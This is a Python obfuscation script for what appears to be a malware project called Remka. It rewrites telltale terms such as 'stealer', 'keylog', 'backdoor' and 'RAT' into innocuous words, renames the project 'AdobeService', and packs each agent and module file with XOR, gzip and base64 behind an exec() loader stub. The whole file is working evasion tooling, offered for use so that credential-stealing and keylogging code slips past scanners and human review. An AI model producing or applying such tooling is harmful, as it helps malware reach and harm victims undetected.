# Remka Code Obfuscator
# Multi-layer encryption: XOR + base64 + gzip + base64

import os
import sys
import base64
import gzip
import random
import re

XOR_KEY = b'iausdfgawiIUIII'

# Trigger words to replace
REPLACEMENTS = {
    'stealer': 'collector',
    'Stealer': 'Collector', 
    'steal': 'collect',
    'Steal': 'Collect',
    'password': 'credential',
    'Password': 'Credential',
    'keylog': 'input_monitor',
    'Keylog': 'InputMonitor',
    'inject': 'insert',
    'Inject': 'Insert',
    'hook': 'intercept',
    'Hook': 'Intercept',
    'malware': 'software',
    'Malware': 'Software',
    'trojan': 'agent',
    'Trojan': 'Agent',
    'backdoor': 'remote_access',
    'Backdoor': 'RemoteAccess',
    'exploit': 'utility',
    'Exploit': 'Utility',
    'payload': 'data',
    'Payload': 'Data',
    'victim': 'target',
    'Victim': 'Target',
    'infection': 'installation',
    'Infection': 'Installation',
    'bot': 'client',
    'Bot': 'Client',
    'rat': 'remote_tool',
    'RAT': 'RemoteTool',
    'Remka': 'AdobeService',
    'remka': 'adobe_service',
    'BSOD': 'system_error',
    'bsod': 'sys_err',
    'screamer': 'alert_system',
    'Screamer': 'AlertSystem',
}

def xor_encrypt(data: bytes, key: bytes) -> bytes:
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def obfuscate_code(code: str) -> str:
    """Replace trigger words"""
    result = code
    for old, new in REPLACEMENTS.items():
        result = result.replace(old, new)
    return result

def encrypt_file(content: bytes) -> bytes:
    """Multi-layer encryption: XOR -> gzip -> base64"""
    # Layer 1: XOR
    xored = xor_encrypt(content, XOR_KEY)
    
    # Layer 2: gzip compress
    compressed = gzip.compress(xored)
    
    # Layer 3: base64
    encoded = base64.b64encode(compressed)
    
    # Create loader stub
    loader = f'''import base64,gzip
k=b'{XOR_KEY.decode()}'
def d(x):return bytes([b^k[i%len(k)]for i,b in enumerate(x)])
exec(d(gzip.decompress(base64.b64decode(b'{encoded.decode()}'))))
'''
    return loader.encode()

def process_file(input_path: str, output_path: str):
    """Process single Python file"""
    with open(input_path, 'rb') as f:
        content = f.read()
    
    # Decode and obfuscate
    try:
        code = content.decode('utf-8')
        code = obfuscate_code(code)
        content = code.encode('utf-8')
    except:
        pass
    
    # Encrypt
    encrypted = encrypt_file(content)
    
    with open(output_path, 'wb') as f:
        f.write(encrypted)
    
    print(f"[+] Encrypted: {os.path.basename(input_path)} -> {os.path.basename(output_path)}")

def main():
    if len(sys.argv) < 3:
        print("Usage: python obfuscate.py <input_dir> <output_dir>")
        return
    
    input_dir = sys.argv[1]
    output_dir = sys.argv[2]
    
    os.makedirs(output_dir, exist_ok=True)
    
    # Process agent.py
    agent_in = os.path.join(input_dir, 'agent.py')
    agent_out = os.path.join(output_dir, 'agent.py')
    if os.path.exists(agent_in):
        process_file(agent_in, agent_out)
    
    # Process modules
    modules_in = os.path.join(input_dir, 'modules')
    modules_out = os.path.join(output_dir, 'modules')
    
    if os.path.exists(modules_in):
        os.makedirs(modules_out, exist_ok=True)
        for fname in os.listdir(modules_in):
            if fname.endswith('.py'):
                process_file(
                    os.path.join(modules_in, fname),
                    os.path.join(modules_out, fname)
                )
    
    print("[+] All files encrypted!")

if __name__ == "__main__":
    main()
